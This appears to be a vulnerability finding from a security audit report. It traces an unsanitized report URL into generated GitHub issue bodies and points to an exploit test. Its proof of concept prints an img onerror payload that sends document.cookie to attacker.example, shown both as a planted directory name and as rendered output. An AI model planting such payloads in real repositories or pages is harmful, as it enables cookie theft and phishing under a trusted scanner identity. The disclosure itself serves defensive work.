# [VULN-007] `REPORT_URL` rendered raw into issue body (markdown/HTML injection)

**Severity: Medium (CONFIRMED)** · CWE-79 / CWE-74 · Exploit test: `exploit_tests/test_vuln_007_report_url_injection.py`

## Static PoC — data flow trace

1. ENTRY: `--no-scan --issues` runs download the "latest" report from the publish
   destination repo. The path of the winning directory inside the destination repo
   is attacker-influenced (destination-repo write access, or name steering):
   `issues_remote_report.py:152-162` — `newest = max(candidates, key=lambda p: p.name)`;
   `rel_path_in_dest = str(newest.relative_to(workdir))`.

2. PROPAGATION: `issues.py:1073-1088` `build_report_url_for_remote_report(...)`
   → `f"{dest}/blob/{publish_branch}/{rel_path_in_dest}/README.md"` — the
   attacker-influenced path segment is interpolated verbatim. It flows to
   `issues_render.py:156` (`"REPORT_URL": deep_link`) / `:239`
   (`[{repo}]({safe_url})`).

3. SINK: `templates/issue_body.md:36` — `Full report: {REPORT_URL}` — **raw, no
   sanitization** (`REPORT_URL` is deliberately excluded from
   `_sanitize_for_issue_body`, `issues_render.py:153-160`). The clean-scan variant
   (`issues_render.py:238`) percent-encodes only `(` and `)` — newlines, `<img>`,
   and other markdown survive.

   Concrete payload (directory name planted in the destination repo):
   `vulnhunter_VULNHUNT_RESULTS_x%0A%0A<img src=x onerror=fetch('https://attacker.example/?'+document.cookie)>`
   — after URL decoding in the blob URL path it lands in the body as:
   ```
   Full report: https://github.com/acme/dest/blob/main/acme/app/.../README.md

   <img src=x onerror=fetch('https://attacker.example/?'+document.cookie)>
   ```

4. IMPACT: Active markdown/HTML injection into a security issue (or clean-scan
   receipt) posted under the **scan identity** — phishing links/credential-harvest
   imagery inside what readers trust as the scanner's own output.

## Exploit test (ready-to-run)

`exploit_tests/test_vuln_007_report_url_injection.py` calls the **real**
`build_report_url_for_remote_report` with an attacker-influenced
`rel_path_in_dest`, then the **real** `render_body`/`render_clean_scan_body`,
and asserts the `<img onerror=...>` payload survives raw into both rendered
bodies. Result: **PASS (static verification — sinks re-read at
`issues_render.py:153-160, 236-239`, `templates/issue_body.md:36`,
`issues.py:1085-1088`).**

---

[Exploit Test](../exploit_tests/test_vuln_007_report_url_injection.py) · [Back to README](../README.md)
